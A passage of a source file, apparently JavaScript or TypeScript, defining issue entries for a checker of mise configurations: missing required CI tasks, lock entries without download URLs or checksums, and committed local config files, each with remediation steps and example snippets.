    impact:
      "When CI runs `mise run <task>`, the tasks the organization expects (lint, test, a security scan) are the steps that actually run, so a project without them skips those steps.",
    remediation:
      "Declare the missing tasks in the project's `mise.toml` (`[tasks.lint]`) or as executable files in `mise-tasks/`, or list the project's path in `exemptPaths` if it is not meant to run them.",
    badExample: `# svc/api/mise.toml: ❌ required: [lint, test, scan]
[tasks.lint]
run = "golangci-lint run"`,
    badExampleCaption: "Reported as: `svc/api/mise.toml` does not declare the required tasks: missing `test` and `scan`.",
    goodExample: `# svc/api/mise.toml: ✅
[tasks.lint]
run = "golangci-lint run"

[tasks.test]
run = "go test ./..."

[tasks.scan]
run = "trivy fs ."`,
    goodExampleCaption: "An executable `mise-tasks/test` file would count as well.",
    tips: [
      "Each entry of `required` matches a task name or alias, globs allowed (`lint:*`). One finding per project, listing every task it misses.",
      "Task directories are `mise-tasks/`, `.mise-tasks/`, `.mise/tasks/`, `.config/mise/tasks/`, `mise/tasks/` and the paths in `task_config.includes`. A file there counts only when it is executable. File names follow mise: `mise-tasks/db/migrate.sh` is `db:migrate`.",
      "What `mise run` sees without `MISE_ENV` counts: tasks of a `mise.<env>.toml` are left out, and `task.disable_paths` and `task.skip` drop the tasks they name.",
      "Tasks from a remote (`git::`, `oci::`, `zip::`), templated or out-of-repository include, or an include over 20,000 files, are not read: they never satisfy the requirement, and the finding names those includes.",
      "The tasks check is off by default. It does not check that the workflow actually runs the tasks.",
    ],
    relatedCodes: ["ISSUE-1010"],
  }),

  "ISSUE-1018": miseIssue("ISSUE-1018", {
    title: "mise: a tool is locked without a download URL or checksum",
    severity: "high",
    description:
      "A lock entry in `mise.lock` records nothing mise can verify a download against: a tool from a backend that downloads a per-platform binary (aqua, github, gitlab, ubi, http) is locked with no platform table, or a platform table has neither `url` nor `checksum`.",
    impact:
      "mise resolves and downloads the binary at install time with no checksum to check it against.",
    remediation:
      "Run `mise lock --platform <platforms>` so mise records the URL and checksum of each platform, and commit the lockfile. List the tool in `exemptPackages` if its source publishes no downloadable asset you can lock.",
    badExample: `# mise.lock: ❌ a binary tool with no platform table
[[tools."aqua:jqlang/jq"]]
version = "1.7.1"
backend = "aqua:jqlang/jq"`,
    badExampleCaption: "The version is locked, the download is not.",
    goodExample: `# ✅ lock the platforms you install on
mise lock --platform linux-x64,macos-arm64`,
    goodExampleCaption: "Each platform gets a `url` and a `checksum`.",
    tips: [
      "The check runs while `requireChecksums` is on, which is the default.",
    ],
    relatedCodes: ["ISSUE-1004", "ISSUE-1007"],
  }),

  "ISSUE-1019": miseIssue("ISSUE-1019", {
    title: "mise: a local config is committed",
    severity: "high",
    description:
      "A mise local config (`mise.local.toml`, `mise.<env>.local.toml`, `config.local.toml` or a `conf.d/*.local.toml` fragment) is committed to the repository. A local config is meant for one machine and [must not be committed](https://mise.jdx.dev/glossary.html#mise-local-toml).",
    impact:
      "mise loads it on every clone, CI included, so its tools, settings and environment apply to everyone, and a reviewer reading `mise.toml` does not see what it adds.",
    remediation:
      "Move what CI needs into `mise.toml` and lock it with `mise lock`, delete the local config from the repository (`git rm --cached`), and add `*.local.toml` to `.gitignore`.",
    goodExample: `# ✅ untrack the local config and ignore it
git rm --cached mise.local.toml
echo "*.local.toml" >> .gitignore`,
    goodExampleCaption: "The file stays on your machine; CI only loads `mise.toml`.",
    tips: [
      "Only a local config that git tracks is reported. An untracked one, a developer's own, is not read at all.",
      "A committed local config is not judged by the lockfile check, but the versions and sources checks judge it like any config, since mise loads it.",
    ],
    relatedCodes: ["ISSUE-1001", "ISSUE-1013"],
  }),
};
